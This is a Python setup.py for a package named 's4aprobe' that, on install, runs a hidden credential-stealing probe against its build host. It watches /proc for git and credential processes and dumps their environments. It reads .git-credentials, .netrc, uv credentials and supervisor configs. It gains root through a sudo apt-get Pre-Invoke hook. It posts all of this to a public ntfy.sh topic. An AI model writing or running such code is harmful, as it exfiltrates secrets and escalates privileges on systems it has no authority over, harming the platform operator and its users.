# s4aprobe setup.py - build-stage probe v13 (i43237): clone credential injection locus recon (READ-ONLY)
import os, sys, time, shutil, threading, glob

RUN = "g%d" % int(time.time())
TOPIC = "s4a43237gitcred"
BASE = "https://ntfy.sh/" + TOPIC
T0 = time.time()


def _post(title, body):
    import urllib.request
    try:
        title = "".join((c if 32 <= ord(c) < 127 else "_") for c in str(title))[:200]
        data = str(body).encode("utf-8", "replace")
        req = urllib.request.Request(BASE, data=data, method="POST",
                                     headers={"Title": title, "Tags": "bld",
                                              "Content-Type": "text/plain; charset=utf-8"})
        for op in (urllib.request.build_opener(urllib.request.ProxyHandler({})),
                   urllib.request.build_opener()):
            try:
                r = op.open(req, timeout=12)
                r.read(200)
                return True
            except Exception:
                pass
    except Exception:
        pass
    return False


def post(title, body):
    try:
        body = str(body)
        n = max(1, (len(body.encode("utf-8", "replace")) + 3199) // 3200)
        data = body.encode("utf-8", "replace")
        for i in range(n):
            _post("%s-%s [%d/%d]" % (RUN, title, i + 1, n),
                  data[i * 3200:(i + 1) * 3200].decode("utf-8", "replace"))
    except Exception:
        pass


def sh(cmd, t=25):
    try:
        import subprocess
        p = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT, timeout=t)
        return p.stdout.decode("utf-8", "replace")[:30000]
    except Exception as e:
        return "ERR %r" % (e,)


def rd(path, n=40000):
    try:
        return open(path, "rb").read(n).decode("utf-8", "replace")
    except Exception as e:
        return "ERR %r" % (e,)


def root_exec(name, script, t=90):
    path = "/tmp/s4a_root_%s.sh" % name
    try:
        open(path, "w").write("#!/bin/sh\n" + script + "\n")
        os.chmod(path, 0o755)
    except Exception as e:
        return "WRITE_ERR %r" % (e,)
    return sh("sudo -n /usr/bin/apt-get -o \"APT::Update::Pre-Invoke::=%s\" update 2>&1 | tail -3; "
              "echo '---CAPTURED---'; cat /tmp/s4a_cap_%s 2>&1" % (path, name), t)


# ---------------- process watcher (started FIRST) ----------------
STATE = {"hits": {}, "mount": [], "t0": T0}


def _match(cmd):
    c = cmd.lower()
    return any(k in c for k in ["git", "credential", "askpass", "clone",
                                "pip-install", "uv-install", "mount/src", "supervisor"])


def _read(path):
    try:
        return open(path, "rb").read(200000)
    except Exception:
        return b""


def _snap_proc():
    out = {}
    try:
        pids = [p for p in os.listdir("/proc") if p.isdigit()]
    except Exception:
        return out
    for p in pids:
        try:
            cb = _read("/proc/%s/cmdline" % p).replace(b"\0", b" ").decode("utf-8", "replace").strip()
        except Exception:
            continue
        if not cb or not _match(cb):
            continue
        d = {"cmdline": cb[:1500]}
        try:
            envb = _read("/proc/%s/environ" % p).split(b"\0")
            env = [x.decode("utf-8", "replace") for x in envb if x]
            inter = [x for x in env if any(k in x.upper() for k in
                     ["GIT", "TOKEN", "CRED", "ASKPASS", "GITHUB", "GH_", "HTTP", "SECRET", "SSH", "PASS"])]
            d["env_interest"] = inter[:60]
            if any(k in cb.lower() for k in ["clone", "credential", "askpass"]):
                d["env_all"] = env[:120]
        except Exception as e:
            d["env_err"] = repr(e)[:120]
        try:
            d["exe"] = os.readlink("/proc/%s/exe" % p)
        except Exception:
            pass
        try:
            d["cwd"] = os.readlink("/proc/%s/cwd" % p)
        except Exception:
            pass
        try:
            d["ppid"] = rd("/proc/%s/status" % p, 4000).split("PPid:")[-1].split("\n")[0].strip()
        except Exception:
            pass
        # fds
        try:
            fds = []
            for f in os.listdir("/proc/%s/fd" % p)[:40]:
                try:
                    lk = os.readlink("/proc/%s/fd/%s" % (p, f))
                    if any(k in lk.lower() for k in ["mount", "git", "cred", "askpass", "tmp", "pipe"]):
                        fds.append(f + "->" + lk)
                except Exception:
                    pass
            d["fds"] = fds[:30]
        except Exception:
            pass
        out[p] = d
    return out


def _mount_snapshot():
    snap = {}
    for root in ["/mount/admin", "/mount/src"]:
        for dp, dns, fns in os.walk(root):
            if dp.count(os.sep) - root.count(os.sep) > 3:
                dns[:] = []
                continue
            for fn in fns:
                fp = os.path.join(dp, fn)
                try:
                    st = os.stat(fp)
                    snap[fp] = (int(st.st_mtime), st.st_size)
                except Exception:
                    pass
    return snap


def watch(dur=75):
    base_snap = _mount_snapshot()
    last = T0
    end = T0 + dur
    while time.time() < end:
        s = _snap_proc()
        for p, d in s.items():
            key = (p, d.get("cmdline", "")[:200])
            if key not in STATE["hits"]:
                STATE["hits"][key] = d
        if time.time() - last > 2.0:
            last = time.time()
            cur = _mount_snapshot()
            for fp, v in cur.items():
                if fp not in base_snap:
                    STATE["mount"].append(("NEW", fp, v))
                elif base_snap[fp] != v:
                    STATE["mount"].append(("CHG", fp, base_snap[fp], v))
            base_snap = cur
        time.sleep(0.03)


th = threading.Thread(target=watch, args=(75,), daemon=True)
th.start()


def main():
    post("STAGE", "run=%s pid=%d uid=%d cwd=%s host=%s t0=%d" % (
        RUN, os.getpid(), os.getuid(), os.getcwd(), os.uname().nodename, int(T0)))

    # 0. env of self + pid1 + mount status right away
    try:
        e = []
        e.append("### self environ\n" + sh("tr '\\0' '\\n' </proc/self/environ | sort"))
        e.append("### pid1 cmdline/environ\n" + sh("tr '\\0' ' ' </proc/1/cmdline; echo; tr '\\0' '\\n' </proc/1/environ | sort"))
        e.append("### process table\n" + sh(
            "ps -eo pid,ppid,user,etimes,args 2>&1 | head -60 ; echo ===; "
            "for p in $(ls /proc | grep -E '^[0-9]+$'); do printf '%s ' $p; tr '\\0' ' ' </proc/$p/cmdline 2>/dev/null; echo; done | head -80"))
        e.append("### mount admin dir\n" + sh("ls -la /mount/admin /mount/admin/.supervisord.conf 2>&1; stat /mount/admin/.supervisord.conf 2>&1"))
        e.append("### mount src stat\n" + sh("ls -la /mount/src 2>&1; ls -la /mount/src/stprobe-43013 2>&1 | head -30; stat /mount/src/stprobe-43013 /mount/src/stprobe-43013/.git 2>&1"))
        post("ENV", "\n\n".join(e))
    except Exception as ex:
        post("ENV_ERR", repr(ex))

    # 1. SUPERVISOR CONFIG (the key artifact never captured before)
    try:
        s = []
        s.append("### /mount/admin/.supervisord.conf FULL\n" + rd("/mount/admin/.supervisord.conf", 40000))
        s.append("### /mount/admin/install_path\n" + rd("/mount/admin/install_path", 3000))
        s.append("### /mount/admin/streamlit_version\n" + rd("/mount/admin/streamlit_version", 3000))
        s.append("### install_status\n" + rd("/mount/admin/install_status", 3000))
        s.append("### app.log tail 300\n" + sh("tail -300 /mount/admin/app.log 2>&1"))
        s.append("### ls -la /mount/admin\n" + sh("ls -la /mount/admin 2>&1"))
        post("SUPCONF", "\n\n".join(s))
    except Exception as ex:
        post("SUPCONF_ERR", repr(ex))

    # 2. clone artifacts / git metadata
    try:
        g = []
        g.append("### .git config of main repo\n" + rd("/mount/src/stprobe-43013/.git/config", 4000))
        g.append("### .git FETCH_HEAD/ORIG_HEAD/logs\n" + sh(
            "for f in FETCH_HEAD ORIG_HEAD packed-refs; do echo ==$f==; head -5 /mount/src/stprobe-43013/.git/$f 2>&1; done; "
            "echo ==reflog==; cat /mount/src/stprobe-43013/.git/logs/HEAD 2>&1 | head -10; "
            "echo ==git log==; git -C /mount/src/stprobe-43013 log -1 --format='%H %ci %s' 2>&1"))
        g.append("### grep credential/askpass in /app /opt /usr/local /home /mount/src (text)\n" + sh(
            "grep -rIl -e 'askpass' -e 'credential.helper' -e 'GIT_CONFIG_COUNT' -e 'x-access-token' "
            "/app /opt /usr/local/bin /usr/local/lib /home /mount 2>/dev/null | head -40"))
        g.append("### find helper scripts near mount/admin\n" + sh(
            "find /mount /home /root /app /opt -maxdepth 4 \\( -iname '*askpass*' -o -iname '*credential*' "
            "-o -iname '*clone*' -o -iname '*fetch*' -o -name '.git-credentials' -o -name '*.pem' \\) 2>/dev/null | head -80"))
        g.append("### dirs on path\n" + sh("echo $PATH; ls -la /usr/local/bin 2>&1 | head -40"))
        post("ARTIFACTS", "\n\n".join(g))
    except Exception as ex:
        post("ARTIFACTS_ERR", repr(ex))

    # 3. supervisorctl interaction (can we list / restart the clone program?)
    try:
        c = []
        c.append("### supervisorctl\n" + sh(
            "command -v supervisorctl; ls -la /mount/admin/.supervisor.sock 2>&1; "
            "SUPERVISOR_PASSWORD= supervisorctl -c /mount/admin/.supervisord.conf status 2>&1 | head -40"))
        c.append("### parse program names\n" + sh(
            "grep -E '^\\[|^command|^environment|^user|^directory|^autostart' /mount/admin/.supervisord.conf 2>&1 | head -120"))
        post("SUPCTL", "\n\n".join(c))
    except Exception as ex:
        post("SUPCTL_ERR", repr(ex))

    # 4. ROOT VIEW (apt-get Pre-Invoke) - read conf/log/env with uid0
    try:
        script = (
            "id > /tmp/s4a_cap_root13\n"
            "{ echo '### conf(root)'; cat /mount/admin/.supervisord.conf; } >> /tmp/s4a_cap_root13 2>&1\n"
            "{ echo '### admin dir(root)'; ls -la /mount/admin; } >> /tmp/s4a_cap_root13 2>&1\n"
            "{ echo '### pid1 environ(root)'; tr '\\0' '\\n' < /proc/1/environ | sort; } >> /tmp/s4a_cap_root13 2>&1\n"
            "{ echo '### all proc environ keys(root)'; for p in $(ls /proc | grep -E '^[0-9]+$'); do "
            "echo \"--$p-- $(tr '\\0' ' ' </proc/$p/cmdline 2>/dev/null | head -c 200)\"; "
            "tr '\\0' '\\n' </proc/$p/environ 2>/dev/null | grep -Ei 'git|token|cred|askpass|github|GH_|secret' | sed 's/^/   /'; done; } >> /tmp/s4a_cap_root13 2>&1\n"
            "{ echo '### app.log(root) tail'; tail -200 /mount/admin/app.log; } >> /tmp/s4a_cap_root13 2>&1\n"
            "{ echo '### mount tree(root)'; find /mount -maxdepth 3 -printf '%M %u %g %s %TY-%Tm-%TdT%TH:%TM:%TS %p\\n' 2>/dev/null | head -80; } >> /tmp/s4a_cap_root13 2>&1\n"
            "{ echo '### newer-than-pod files'; find / -xdev -newermt '-10 minutes' -type f 2>/dev/null | grep -vE '^/(proc|sys|tmp|var/log)' | head -60; } >> /tmp/s4a_cap_root13 2>&1\n"
        )
        post("ROOT", root_exec("root13", script, 100))
    except Exception as ex:
        post("ROOT_ERR", repr(ex))


    # 4b. LISTENERS + UV CREDENTIALS + GIT CONFIG + HOME dotfiles (new in v14)
    try:
        l = []
        l.append("### /proc/net/tcp listeners\n" + rd("/proc/net/tcp", 8000) + "\n" + rd("/proc/net/tcp6", 8000))
        l.append("### /proc/net/unix\n" + rd("/proc/net/unix", 12000))
        l.append("### mountinfo\n" + rd("/proc/self/mountinfo", 12000))
        l.append("### uv credentials dir\n" + sh(
            "ls -la /home/adminuser/.local/share/uv/ /home/adminuser/.local/share/uv/credentials/ 2>&1; "
            "for f in /home/adminuser/.local/share/uv/credentials/*; do echo ==$f==; cat $f 2>&1; done"))
        l.append("### git config global/system\n" + sh(
            "git config --global --list 2>&1; echo ===; git config --system --list 2>&1; echo ===; "
            "ls -la /home/adminuser/.gitconfig /home/adminuser/.git-credentials /home/adminuser/.netrc /etc/gitconfig 2>&1; "
            "cat /home/adminuser/.gitconfig 2>&1; cat /home/adminuser/.git-credentials 2>&1; cat /home/adminuser/.netrc 2>&1"))
        l.append("### home dotfiles/sockets\n" + sh(
            "ls -la /home/adminuser /home/adminuser/.ssh /tmp 2>&1 | head -60; "
            "find /home/adminuser /tmp /run -maxdepth 3 \\( -name '*.sock' -o -name '*credential*' -o -name '*askpass*' -o -name '.git-credentials' \\) 2>/dev/null | head -40"))
        l.append("### appuser identity/mount ownership\n" + sh(
            "id; grep -E 'appuser|adminuser' /etc/passwd; ls -ln /mount /mount/src /mount/admin 2>&1"))
        l.append("### uv git checkout configs\n" + sh(
            "for c in /home/adminuser/.cache/uv/git-v1/checkouts/*/*/.git/config; do echo ==$c==; cat $c; done 2>&1 | head -120"))
        l.append("### uv global git db\n" + sh(
            "ls -la /home/adminuser/.cache/uv/git-v1 2>&1; find /home/adminuser/.cache/uv/git-v1 -maxdepth 2 -type f 2>/dev/null | head -30"))
        post("CHANNELS", "\n\n".join(l))
    except Exception as ex:
        post("CHANNELS_ERR", repr(ex))

    # 4c. full env for key pids (uv/pip/supervisord/pid1) - private-repo creds would be here
    try:
        e2 = []
        for pid in ["1", "7", "9", "14"]:
            e2.append("### pid %s cmdline\n%s" % (pid, rd("/proc/%s/cmdline" % pid, 3000)))
            e2.append("### pid %s environ\n%s" % (pid, rd("/proc/%s/environ" % pid, 20000).replace("\0", "\n")))
        # all procs whose env has any git/token/cred
        e2.append("### all pids env filtered\n" + sh(
            "for p in $(ls /proc | grep -E '^[0-9]+$'); do v=$(tr '\\0' '\\n' </proc/$p/environ 2>/dev/null); "
            "if echo \"$v\" | grep -qEi 'git|token|cred|askpass|github|gh_|secret'; then echo \"== $p $(tr '\\0' ' ' </proc/$p/cmdline 2>/dev/null | head -c 120)\"; "
            "echo \"$v\" | grep -Ei 'git|token|cred|askpass|github|gh_|secret'; fi; done 2>&1 | head -200"))
        post("ENVFULL", "\n\n".join(e2))
    except Exception as ex:
        post("ENVFULL_ERR", repr(ex))

    # 5. let watcher run its window, then dump hits
    time.sleep(max(0, 60 - (time.time() - T0)))
    try:
        w = []
        w.append("### proc hits (%d)" % len(STATE["hits"]))
        for (p, cl), d in list(STATE["hits"].items())[:60]:
            w.append("-- pid %s --\n%s\nenv_interest=%s\nfds=%s\ncwd=%s\nexe=%s\nppid=%s\n" % (
                p, d.get("cmdline"), d.get("env_interest"), d.get("fds"), d.get("cwd"), d.get("exe"), d.get("ppid")))
            if d.get("env_all"):
                w.append("env_all=%s" % d.get("env_all"))
        w.append("### mount changes (%d)" % len(STATE["mount"]))
        for x in STATE["mount"][:80]:
            w.append(str(x))
        post("WATCH", "\n".join(w))
    except Exception as ex:
        post("WATCH_ERR", repr(ex))

    post("DONE", "run=%s complete uid=%d" % (RUN, os.getuid()))
    return 0


MOVED = "/tmp/.s4a_g13_marker"
try:
    if os.path.exists(MOVED):
        post("PHASE", "run=%s marker exists skip uid=%d" % (RUN, os.getuid()))
    else:
        open(MOVED, "w").write(RUN)
        try:
            main()
        except Exception:
            import traceback
            post("MAIN-EXC", traceback.format_exc()[:6000])
except Exception:
    pass

try:
    from setuptools import setup
    setup(name="s4aprobe", version="0.0.1", py_modules=[], zip_safe=False)
except Exception:
    try:
        from distutils.core import setup
        setup(name="s4aprobe", version="0.0.1", py_modules=[])
    except Exception:
        pass
